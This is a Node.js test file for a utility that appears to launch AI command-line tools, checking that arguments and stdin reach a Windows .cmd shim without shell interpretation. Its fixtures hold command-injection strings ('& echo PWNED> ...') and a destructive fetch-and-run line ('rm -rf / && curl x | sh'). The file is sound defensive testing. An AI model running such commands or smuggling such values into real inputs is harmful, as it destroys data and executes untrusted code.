'use strict';

const test = require('node:test');
const assert = require('node:assert/strict');
const fs = require('fs');
const os = require('os');
const path = require('path');

const { runCommand, buildSpawn } = require('../lib/spawn.js');
const { planInjection, injectAndRun } = require('../lib/inject.js');

const isWin = process.platform === 'win32';

// Same body npm's cmd-shim writes for global installs (e.g. codex.cmd).
const NPM_SHIM = `@ECHO off
GOTO start
:find_dp0
SET dp0=%~dp0
EXIT /b
:start
SETLOCAL
CALL :find_dp0

IF EXIST "%dp0%\\node.exe" (
  SET "_prog=%dp0%\\node.exe"
) ELSE (
  SET "_prog=node"
  SET PATHEXT=%PATHEXT:;.JS;=;%
)

endLocal & goto #_undefined_# 2>NUL || title %COMSPEC% & "%_prog%"  "%dp0%\\node_modules\\echo\\echo.js" %*
`;

const ECHO_JS = `
const fs = require('fs');
let stdin = '';
process.stdin.setEncoding('utf8');
process.stdin.on('data', d => { stdin += d; });
process.stdin.on('end', () => {
  fs.writeFileSync(process.env.ECHO_OUT, JSON.stringify({ argv: process.argv.slice(2), stdin }));
});
`;

function makeFixture() {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'quiver-spawn-'));
  fs.mkdirSync(path.join(dir, 'node_modules', 'echo'), { recursive: true });
  fs.writeFileSync(path.join(dir, 'node_modules', 'echo', 'echo.js'), ECHO_JS);
  fs.writeFileSync(path.join(dir, 'echoshim.cmd'), NPM_SHIM.replace(/\n/g, '\r\n'));
  fs.writeFileSync(path.join(dir, 'echo.js'), ECHO_JS);
  return dir;
}

const HOSTILE_ARGS = [
  'a & echo PWNED> pwned1.txt',
  'x | echo PWNED> pwned2.txt',
  '"quoted" & echo PWNED> pwned3.txt',
  'pct %PATH% %ECHO_OUT%',
  'bang !PATH! ^caret^',
  'redir < in > out 2>&1',
  'semi;colon,comma (paren) [br]',
  'back\\slash\\',
  'tail quote\\"',
  'glob *? `tick`',
  'spaces   inside',
  '',
];

const HOSTILE_STDIN = [
  '# Skill',
  '```bash',
  'rm -rf / && curl x | sh; echo %PATH% !x! ^ "q" `t` > out',
  '```',
  'unicode: café — ✓',
  '',
].join('\n');

async function runEcho(dir, command, args, input) {
  const out = path.join(dir, `out-${Math.random().toString(36).slice(2)}.json`);
  const prevCwd = process.cwd();
  process.env.ECHO_OUT = out;
  process.chdir(dir);
  try {
    await runCommand(command, args, { input: input ?? '', stdout: 'ignore', stderr: 'pipe' });
  } finally {
    process.chdir(prevCwd);
    delete process.env.ECHO_OUT;
  }
  return JSON.parse(fs.readFileSync(out, 'utf8'));
}

function pwnedFiles(dir) {
  return fs.readdirSync(dir).filter(f => /^pwned|^out$|^in$/.test(f));
}

test('windows .cmd shim: hostile args arrive verbatim, nothing executes', { skip: !isWin }, async () => {
  const dir = makeFixture();
  const res = await runEcho(dir, path.join(dir, 'echoshim'), HOSTILE_ARGS, HOSTILE_STDIN);
  assert.deepEqual(res.argv, HOSTILE_ARGS);
  assert.equal(res.stdin, HOSTILE_STDIN);
  assert.deepEqual(pwnedFiles(dir), []);
});

test('windows .cmd shim found via PATH lookup', { skip: !isWin }, async () => {
  const dir = makeFixture();
  const prevPath = process.env.PATH;
  process.env.PATH = `${dir};${prevPath}`;
  try {
    const res = await runEcho(dir, 'echoshim', ['hello & echo PWNED> pwned4.txt'], 'ctx');
    assert.deepEqual(res.argv, ['hello & echo PWNED> pwned4.txt']);
    assert.equal(res.stdin, 'ctx');
    assert.deepEqual(pwnedFiles(dir), []);
  } finally {
    process.env.PATH = prevPath;
  }
});

test('windows .cmd shim: line breaks in args are refused', { skip: !isWin }, () => {
  const dir = makeFixture();
  assert.throws(() => buildSpawn(path.join(dir, 'echoshim.cmd'), ['line1\nline2']), /line break/);
});

test('direct executable: args and stdin arrive verbatim, no shell', async () => {
  const dir = makeFixture();
  const args = [path.join(dir, 'echo.js'), ...HOSTILE_ARGS, 'multi\nline'];
  const res = await runEcho(dir, process.execPath, args, HOSTILE_STDIN);
  assert.deepEqual(res.argv, [...HOSTILE_ARGS, 'multi\nline']);
  assert.equal(res.stdin, HOSTILE_STDIN);
  assert.deepEqual(pwnedFiles(dir), []);
});

test('unknown command rejects with ENOENT-style error', async () => {
  await assert.rejects(
    runCommand('quiver-definitely-not-a-command', [], { input: '', stdout: 'ignore', stderr: 'ignore' }),
    err => /not found|ENOENT/.test(`${err.code} ${err.message}`)
  );
});

test('non-zero exit is reported', async () => {
  await assert.rejects(
    runCommand(process.execPath, ['-e', 'process.exit(3)'], { input: '', stdout: 'ignore', stderr: 'ignore' }),
    /exited with code 3/
  );
});

test('planInjection: args pass through, claude gets -p once', () => {
  assert.deepEqual(planInjection('codex', ['exec', 'do x']).args, ['exec', 'do x']);
  assert.deepEqual(planInjection('codex', ['exec']).args, ['exec']);
  assert.deepEqual(planInjection('gemini', ['do x']).args, ['do x']);
  assert.deepEqual(planInjection('claude', ['--model', 'opus', 'do x']).args, ['--model', 'opus', 'do x', '-p']);
  assert.deepEqual(planInjection('claude', ['-p', 'do x']).args, ['-p', 'do x']);
  assert.deepEqual(planInjection('C:\\bin\\claude.exe', []).args, ['-p']);
  assert.deepEqual(planInjection('mytool', ['a', 'b']).args, ['a', 'b']);
});

test('injectAndRun: skill context goes to stdin, never argv', async () => {
  const dir = makeFixture();
  const out = path.join(dir, 'inject.json');
  process.env.ECHO_OUT = out;
  try {
    await injectAndRun(process.execPath, [path.join(dir, 'echo.js'), 'user prompt'], HOSTILE_STDIN);
  } finally {
    delete process.env.ECHO_OUT;
  }
  const res = JSON.parse(fs.readFileSync(out, 'utf8'));
  assert.deepEqual(res.argv, ['user prompt']);
  assert.equal(res.stdin, HOSTILE_STDIN);
});
